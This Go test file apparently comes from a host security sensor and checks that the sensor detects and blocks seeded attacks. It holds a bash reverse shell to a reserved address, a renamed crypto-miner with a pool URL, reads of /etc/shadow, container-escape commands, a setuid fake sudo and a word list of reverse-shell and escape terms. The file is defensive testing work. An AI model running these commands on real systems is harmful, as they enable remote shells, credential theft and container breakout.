// Kestiro Copyright 2026. Licensed under the Apache License, Version 2.0.

package shield

import (
	"bytes"
	"context"
	"errors"
	"math/rand"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"
)

// hostLab runs the sensor and keeps the events it produces. It needs root,
// because the kernel shows the activity of other programs to root only.
type hostLab struct {
	mu     sync.Mutex
	events []Event
	seen   int
	policy Policy
	guard  *HostGuard
	// container is the ID of the container that belongs to the test.
	container string
}

func startHostLab(t *testing.T, mode Mode, stop ...func(*hostLab, HostEvent) error) *hostLab {
	t.Helper()
	if st := CheckSensor(); !st.EBPF {
		t.Skipf("this needs root and a kernel with eBPF: %s %s", st.Message, st.Reason)
	}
	l := &hostLab{policy: DefaultPolicy()}
	if err := SetLayer(&l.policy, LayerHost, mode, ""); err != nil {
		t.Fatal(err)
	}
	l.guard = &HostGuard{Policy: func() Policy { return l.policy }}
	if len(stop) > 0 {
		l.guard.Stop = func(e HostEvent) error { return stop[0](l, e) }
	} else if mode == ModeBlock {
		t.Fatal("a sensor that blocks must be told what it may end on this computer")
	}
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan error, 1)
	go func() {
		done <- RunSensor(ctx, func(he HostEvent) {
			l.mu.Lock()
			defer l.mu.Unlock()
			l.seen++
			if l.container != "" && he.InContainer && !l.owns(he.PID) && !l.owns(he.PPID) {
				return // other people's containers on this computer
			}
			l.events = append(l.events, l.guard.Handle(he)...)
		})
	}()
	t.Cleanup(func() {
		cancel()
		if err := <-done; err != nil {
			t.Errorf("sensor: %v", err)
		}
	})
	time.Sleep(500 * time.Millisecond)
	return l
}

// owns reports whether a process runs in the container of the test.
func (l *hostLab) owns(pid int) bool {
	group, _ := os.ReadFile("/proc/" + strconv.Itoa(pid) + "/cgroup")
	return l.container != "" && strings.Contains(string(group), l.container)
}

func (l *hostLab) find(rule string, ok func(Event) bool) (Event, bool) {
	l.mu.Lock()
	defer l.mu.Unlock()
	for _, e := range l.events {
		if e.RuleID == rule && ok(e) {
			return e, true
		}
	}
	return Event{}, false
}

// copyProgram gives a harmless program another name.
func copyProgram(t *testing.T, from, name string) string {
	t.Helper()
	p, err := exec.LookPath(from)
	if err != nil {
		t.Skip(err)
	}
	b, err := os.ReadFile(p)
	if err != nil {
		t.Fatal(err)
	}
	to := filepath.Join(t.TempDir(), name)
	if err := os.WriteFile(to, b, 0o700); err != nil {
		t.Fatal(err)
	}
	return to
}

func TestREQ_MON001_BPFSensorSeesSeededAttacks(t *testing.T) {
	l := startHostLab(t, ModeMonitor)
	run := func(name string, args ...string) {
		out, err := exec.Command(name, args...).CombinedOutput()
		t.Logf("%s %s: %v %.200s", name, strings.Join(args, " "), err, out)
	}
	// Every attack below is a harmless look-alike: nothing listens at the
	// far end, and nothing is changed.
	run(copyProgram(t, "true", "xmrig"), "-o", "stratum+tcp://pool.example.invalid:3333")
	run("timeout", "2", "bash", "-c", "timeout 1 bash -i >& /dev/tcp/192.0.2.1/4444 0>&1")
	run(copyProgram(t, "bash", "stealer"), "-c", "read x </etc/shadow")
	run("timeout", "1", "bash", "-c", "exec 3<>/dev/tcp/192.0.2.1/3333")
	web := copyProgram(t, "bash", "php-fpm")
	run(web, "-c", "bash -c 'id'; true")

	any := func(Event) bool { return true }
	for rule, ok := range map[string]func(Event) bool{
		"host.crypto_miner":  any,
		"host.reverse_shell": any,
		"host.web_shell":     func(e Event) bool { return e.ActorKind == ActorService },
		"host.mining_pool":   func(e Event) bool { return e.Detail["process_id"] != nil },
		"host.sensitive_file": func(e Event) bool {
			return strings.HasSuffix(toString(e.Detail["exe"]), "/stealer")
		},
	} {
		if _, found := l.find(rule, func(Event) bool { return true }); !found {
			waitFor(t, rule, func() bool { _, found := l.find(rule, ok); return found })
		} else if _, found := l.find(rule, ok); !found {
			e, _ := l.find(rule, any)
			t.Errorf("%s: %+v", rule, e)
		}
	}
}

func toString(v any) string { s, _ := v.(string); return s }

func TestREQ_MON001_ContainerEscapeAttempts(t *testing.T) {
	image := os.Getenv("KESTIRO_TEST_IMAGE")
	if image == "" {
		t.Skip("set KESTIRO_TEST_IMAGE to a small image that is on this computer")
	}
	l := startHostLab(t, ModeMonitor)
	// A normal container start, which must stay quiet.
	if out, err := exec.Command("docker", "run", "--rm", "-m", "64m", "--name", "kb-w2-runtime-quiet", image, "sh", "-c", "ls / >/dev/null; id").CombinedOutput(); err != nil {
		t.Fatalf("normal container: %v %s", err, out)
	}
	time.Sleep(time.Second)
	if e, found := l.find("host.container_escape", func(Event) bool { return true }); found {
		t.Fatalf("a normal container start raised an alarm: %+v", e)
	}
	// The attempts fail, because the container has no extra rights.
	for _, cmd := range []string{"unshare -U true", "mount -t proc proc /mnt", "nsenter -t 1 -m true"} {
		out, err := exec.Command("docker", "run", "--rm", "-m", "64m", "--name", "kb-w2-runtime-escape", image, "sh", "-c", cmd+"; true").CombinedOutput()
		t.Logf("%s: %v %s", cmd, err, out)
	}
	waitFor(t, "an attempt to leave a container", func() bool {
		_, found := l.find("host.container_escape", func(e Event) bool { return e.Detail["in_container"] == true })
		return found
	})
}

func TestREQ_MON001_BlockModeEndsOnlyTheAttack(t *testing.T) {
	l, mine := blockingLab(t)
	miner := mine(exec.Command(copyProgram(t, "sleep", "xmrig"), "20"))
	normal := mine(exec.Command("sleep", "20"))
	for _, c := range []*exec.Cmd{normal, miner} {
		if err := c.Start(); err != nil {
			t.Fatal(err)
		}
	}
	defer func() { normal.Process.Kill(); normal.Wait() }()
	ended := make(chan error, 1)
	start := time.Now()
	go func() { ended <- miner.Wait() }()
	select {
	case err := <-ended:
		t.Logf("the miner ended after %s: %v", time.Since(start), err)
	case <-time.After(5 * time.Second):
		miner.Process.Kill()
		t.Fatal("the miner still runs")
	}
	waitFor(t, "the blocked event", func() bool {
		_, found := l.find("host.crypto_miner", func(e Event) bool { return e.Action == ActionBlocked })
		return found
	})
	if err := normal.Process.Signal(os.Signal(nil)); err == nil {
		t.Log("the normal program still runs")
	}
	if pi, ok := readProc(normal.Process.Pid); !ok || pi.comm != "sleep" {
		t.Fatalf("the normal program was ended as well: %+v", pi)
	}
}

// TestREQ_MON001_Overhead measures the sensor on a busy host: how much of
// one processor it uses, and how much longer the work takes with it.
func TestREQ_MON001_Overhead(t *testing.T) {
	if os.Getenv("KESTIRO_MEASURE") == "" {
		t.Skip("set KESTIRO_MEASURE=1 to measure for a minute")
	}
	work := func() time.Duration {
		start := time.Now()
		// 100 program starts a second for 20 seconds, plus file work.
		script := `i=0; while [ $i -lt 2000 ]; do /bin/true; cat /etc/hostname >/dev/null; i=$((i+1)); sleep 0.005; done`
		if out, err := exec.Command("bash", "-c", script).CombinedOutput(); err != nil {
			t.Fatalf("work: %v %s", err, out)
		}
		return time.Since(start)
	}
	work() // both measured rounds then find the same warm computer
	without := work()
	l := startHostLab(t, ModeMonitor)
	load := sensorLoad()
	with := work()
	share := load()
	t.Logf("%d observations", l.seen)
	t.Logf("4,000 program starts: %.2f s without and %.2f s with the sensor (%+.1f%%); the sensor used %.2f%% of one processor",
		without.Seconds(), with.Seconds(), 100*(with.Seconds()/without.Seconds()-1), share)
	if share >= 3 {
		t.Errorf("the sensor used %.2f%% of one processor, the limit is 3%%", share)
	}
}

func TestREQ_MON001_ContainersAreToldFromServices(t *testing.T) {
	for group, want := range map[string]bool{
		"0::/system.slice/docker.service":                                                                 false,
		"0::/system.slice/containerd.service":                                                             false,
		"0::/user.slice/user-1000.slice/user@1000.service/app.slice/docker-desktop.service":               false,
		"0::/system.slice/docker-3f1c2b4a5d6e7f8091a2b3c4d5e6f708192a3b4c5d6e7f8091a2b3c4d5e6f708.scope":  true,
		"12:pids:/docker/3f1c2b4a5d6e7f8091a2b3c4d5e6f708192a3b4c5d6e7f8091a2b3c4d5e6f708":                true,
		"0::/kubepods.slice/kubepods-burstable.slice/cri-containerd-3f1c2b4a5d6e7f8091a2.scope":           true,
		"0::/machine.slice/libpod-3f1c2b4a5d6e7f8091a2b3c4d5e6f708192a3b4c5d6e7f8091a2b3c4d5e6f708.scope": true,
		"0::/lxc.payload.web/system.slice/ssh.service":                                                    true,
	} {
		if got := reContainer.MatchString(group); got != want {
			t.Errorf("%s: container %v, want %v", group, got, want)
		}
	}
	if inContainer(os.Getpid()) != inContainer(os.Getppid()) {
		t.Error("two programs side by side are not told alike")
	}
}

func TestREQ_MON001_ANameDoesNotMakeAContainerEngine(t *testing.T) {
	c := exec.Command(copyProgram(t, "sleep", "runc"), "5")
	if err := c.Start(); err != nil {
		t.Fatal(err)
	}
	defer func() { c.Process.Kill(); c.Wait() }()
	pi, _ := readProc(c.Process.Pid)
	if e := (HostEvent{PID: c.Process.Pid, PPID: os.Getpid(), Comm: "runc", Exe: pi.exe}); engineProcess(&e) {
		t.Errorf("a program that only has the name counts as the container engine: %+v", e)
	}
}

// TestREQ_MON001_WordsNeverHideAnAttack: the cheap question before each
// pattern must say yes whenever the pattern matches.
func TestREQ_MON001_WordsNeverHideAnAttack(t *testing.T) {
	parts := strings.Split("bash|sh|zsh|-i|-e|-c|nc|ncat|10.0.0.1|4444|/dev/tcp/1.2.3.4/1|/dev/udp/|socat|exec:sh|python3|perl|php|ruby|socket|connect|fsockopen(|tcpsocket|mkfifo|telnet|||"+
		"xmrig|stratum+tcp://x|--donate-level|--cpu-priority|--randomx|-a|rx/0|cryptonight|ethash|kawpow|nsenter|-t|1|--target=1|--target|/proc/1/root|release_agent|"+
		"/proc/sys/kernel/core_pattern|/var/run/docker.sock|mount|/dev/sda1|/dev/nvme0n1|/mnt|chroot|/host|unshare|-m|-p|-r|ls|--", "|")
	r := rand.New(rand.NewSource(1))
	hits := 0
	for range 300000 {
		words := make([]string, 2+r.Intn(6))
		for i := range words {
			words[i] = parts[r.Intn(len(parts))]
		}
		cmd := strings.Join(words, " ")
		for re, lines := range map[*regexp.Regexp][][]string{reReverseShell: reverseShellWords, reMinerArgs: minerWords, reEscape: escapeWords} {
			if re.MatchString(cmd) {
				hits++
				if !mayMatch(cmd, lines) {
					t.Fatalf("%q would be missed", cmd)
				}
			}
		}
	}
	if hits < 10000 {
		t.Fatalf("only %d attacks were tried", hits)
	}
}

// blockingLab runs the sensor in block mode, but lets it end only the
// processes of this test: other people may work on the same computer. A
// process that would be ended otherwise is only written down.
func blockingLab(t *testing.T) (l *hostLab, mine func(*exec.Cmd) *exec.Cmd) {
	t.Helper()
	mark := "KESTIRO_LAB=" + filepath.Base(t.TempDir()) + strconv.Itoa(os.Getpid())
	l = startHostLab(t, ModeBlock, func(l *hostLab, e HostEvent) error { // called with l.mu held
		env, _ := os.ReadFile("/proc/" + strconv.Itoa(e.PID) + "/environ")
		if !strings.Contains(string(env), mark) && !l.owns(e.PID) && !(e.InContainer && l.owns(e.PPID)) {
			t.Logf("not a process of this test: %d %s %s %v", e.PID, e.Exe, e.Kind, e.Args)
			return errors.New("not a process of this test")
		}
		return stopProcess(e)
	})
	return l, func(c *exec.Cmd) *exec.Cmd { c.Env = append(os.Environ(), mark); return c }
}

func asUser(uid, name string, args ...string) *exec.Cmd {
	return exec.Command("setpriv", append([]string{"--reuid", uid, "--clear-groups", name}, args...)...)
}

func TestREQ_MON001_SudoWorksUnderABlockingSensor(t *testing.T) {
	user := os.Getenv("SUDO_UID") // someone who may use sudo without a password
	if user == "" || user == "0" {
		t.Skip("run this with sudo, as a user who may use sudo without a password")
	}
	l, mine := blockingLab(t)
	for i := range 15 {
		for _, args := range [][]string{{"sudo", "-n", "sleep", "0.05"}, {"sudo", "-n", "sh", "-c", "sleep 0.05; id"}, {"sudo", "-n", "-u", "nobody", "sleep", "0.05"}, {"sudo", "-n", "su", "nobody", "-s", "/bin/sh", "-c", "sleep 0.05"}} {
			c := mine(asUser(user, args[0], args[1:]...))
			if out, err := c.CombinedOutput(); err != nil {
				t.Fatalf("round %d, %v: %v %s", i, args, err, out)
			}
		}
	}
	time.Sleep(500 * time.Millisecond)
	if e, found := l.find("host.privilege_escalation", func(e Event) bool { return e.Detail["not_stopped"] != "not a process of this test" }); found {
		t.Fatalf("sudo counts as an attack: %+v", e)
	}
	// unix_chkpwd looks into the password file for sudo and is gone within
	// milliseconds.
	if e, found := l.find("host.sensitive_file", func(e Event) bool { return e.Detail["comm"] == "unix_chkpwd" || e.Detail["comm"] == "sudo" }); found {
		t.Fatalf("a sign-in check counts as a wrong read: %+v", e)
	}
	copyOf := copyProgram(t, "bash", "unix_chkpwd") // the name alone does not help
	for range 5 {
		if out, err := mine(exec.Command(copyOf, "-c", "read x </etc/shadow")).CombinedOutput(); err != nil {
			t.Fatalf("%v %s", err, out)
		}
	}
	time.Sleep(500 * time.Millisecond)
	if _, found := l.find("host.sensitive_file", func(e Event) bool { return e.Detail["comm"] == "unix_chkpwd" }); !found {
		t.Fatal("a program that only has the name of a system program was not seen")
	}
}

// Four harmless look-alikes of a program that gives itself root rights.
func TestREQ_MON001_ANameDoesNotGiveRootRights(t *testing.T) {
	l, mine := blockingLab(t)
	// Not the usual folder: many computers ignore setuid files there.
	dir, err := os.MkdirTemp("/var/tmp", "kb-w2-runtime-")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { os.RemoveAll(dir) })
	_ = os.Chmod(dir, 0o755)
	python, err := exec.LookPath("python3")
	if err != nil {
		t.Skip(err)
	}
	fake := filepath.Join(dir, "sudo")
	real, _ := exec.LookPath("bash")
	b, _ := os.ReadFile(real)
	if err := os.WriteFile(fake, b, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(fake, 0o755|os.ModeSetuid); err != nil {
		t.Fatal(err)
	}
	// The kernel lets these two change their user, as after an exploit.
	mayChange := []string{"--reuid", "1000", "--clear-groups", "--inh-caps", "+setuid", "--ambient-caps", "+setuid", python, "-c"}
	for name, c := range map[string]*exec.Cmd{
		"a setuid file called sudo":                  asUser("1000", fake, "-p", "-c", "sleep 20; true"),
		"the same, started by the real sudo":         exec.Command("sudo", "-n", "--preserve-env=KESTIRO_LAB", "-u", "#1000", fake, "-p", "-c", "sleep 20; true"),
		"a program that becomes root and goes on":    exec.Command("setpriv", append(mayChange, "import os,time; time.sleep(.2); os.setuid(0); os.execv('/bin/sleep', ['sleep', '20'])")...),
		"a program that becomes root and starts one": exec.Command("setpriv", append(mayChange, "import os,sys,time; time.sleep(.2); os.setuid(0); sys.exit(os.system('sleep 20') != 0)")...),
	} {
		l.mu.Lock()
		l.events, l.guard.last = nil, nil
		l.mu.Unlock()
		start := time.Now()
		mine(c)
		timer := time.AfterFunc(8*time.Second, func() { _ = c.Process.Kill() })
		out, err := c.CombinedOutput()
		timer.Stop()
		if took := time.Since(start); err == nil || took > 6*time.Second {
			t.Errorf("%s: it was not ended (%s, %v, %s)", name, took, err, out)
		}
		if _, found := l.find("host.privilege_escalation", func(e Event) bool { return e.Action == ActionBlocked }); !found {
			l.mu.Lock()
			t.Errorf("%s: no blocked event: %+v", name, l.events)
			l.mu.Unlock()
		}
	}
}

// Containers of every engine that is installed start, work and end under a
// blocking sensor, and a program in a container that only looks like the
// engine is ended.
func TestREQ_MON001_ContainersStartUnderABlockingSensor(t *testing.T) {
	image := os.Getenv("KESTIRO_TEST_IMAGE")
	if image == "" {
		t.Skip("set KESTIRO_TEST_IMAGE to a small image that is on this computer")
	}
	const name = "kb-w2-runtime-lab"
	defer exec.Command("docker", "rm", "-f", name).Run()
	start := func(l *hostLab, extra ...string) string {
		args := append([]string{"create", "-m", "256m", "--name", name}, extra...)
		out, err := exec.Command("docker", args...).Output()
		if err != nil {
			t.Fatalf("docker %v: %v", args, err)
		}
		id := strings.TrimSpace(string(out))
		l.mu.Lock()
		l.container, l.events, l.guard.last = id, nil, nil
		l.mu.Unlock()
		return id
	}
	alarm := func(l *hostLab) (Event, bool) {
		time.Sleep(700 * time.Millisecond)
		return l.find("host.container_escape", func(e Event) bool { return e.Detail["in_container"] == true })
	}
	l, _ := blockingLab(t)
	engines, _ := exec.Command("docker", "info", "--format", "{{range $k, $v := .Runtimes}}{{$k}} {{end}}").Output()
	for _, engine := range strings.Fields(string(engines)) {
		if strings.HasPrefix(engine, "io.containerd") {
			continue
		}
		for range 3 {
			start(l, "--runtime", engine, "--tmpfs", "/t", "-v", "/etc/hostname:/h:ro", image, "sleep", "30")
			for _, args := range [][]string{{"start", name}, {"exec", name, "sh", "-c", "ls / >/dev/null; id"}, {"exec", "-w", "/t", name, "touch", "x"}, {"rm", "-f", name}} {
				if out, err := exec.Command("docker", args...).CombinedOutput(); err != nil {
					t.Fatalf("%s: docker %v: %v %s", engine, args, err, out)
				}
			}
			if e, found := alarm(l); found {
				t.Fatalf("%s: a normal container counts as an attack: %+v", engine, e)
			}
		}
		t.Logf("%s: three containers started, worked and ended", engine)
	}
	runc, _ := exec.LookPath("runc")
	for what, script := range map[string]string{
		"a program called gvisor_sentry":  "mkdir -p /usr/local/bin/gvisor-bin && cp $(readlink -f /bin/busybox) /usr/local/bin/gvisor-bin/gvisor_sentry && cd /usr/local/bin/gvisor-bin && (exec -a busybox ./gvisor_sentry mount -t tmpfs none /mnt); sleep 0.5",
		"a program called runc":           "cp $(readlink -f /bin/busybox) /tmp/runc && (exec -a busybox /tmp/runc mount -t tmpfs none /mnt); sleep 0.5",
		"a copy of the real engine":       "cp /engine /tmp/runc; /tmp/runc --root /tmp/r run --bundle /b x; sleep 0.5",
		"the real engine, started inside": "/engine --root /tmp/r run --bundle /b x; sleep 0.5",
	} {
		extra := []string{"--cap-add", "SYS_ADMIN", "--security-opt", "apparmor=unconfined", "--security-opt", "seccomp=unconfined"}
		if strings.Contains(what, "real engine") {
			if runc == "" {
				continue
			}
			bundle := t.TempDir()
			_ = os.Mkdir(filepath.Join(bundle, "rootfs"), 0o755)
			if out, err := exec.Command(runc, "spec", "--bundle", bundle).CombinedOutput(); err != nil {
				t.Fatalf("runc spec: %v %s", err, out)
			}
			spec, _ := os.ReadFile(filepath.Join(bundle, "config.json"))
			_ = os.WriteFile(filepath.Join(bundle, "config.json"), bytes.Replace(spec, []byte(`"terminal": true`), []byte(`"terminal": false`), 1), 0o644)
			extra = []string{"--privileged", "-v", runc + ":/engine:ro", "-v", bundle + ":/b", "-v", "/lib/x86_64-linux-gnu:/lib/x86_64-linux-gnu:ro", "-v", "/lib64:/lib64:ro"}
		}
		start(l, append(extra, image, "sh", "-c", script)...)
		out, _ := exec.Command("docker", "start", "-a", name).CombinedOutput()
		if e, found := alarm(l); !found {
			t.Errorf("%s was let through: %s", what, out)
		} else {
			t.Logf("%s: %s %s %v", what, e.Action, e.Sample, e.Detail["not_stopped"])
		}
		_ = exec.Command("docker", "rm", "-f", name).Run()
	}
}
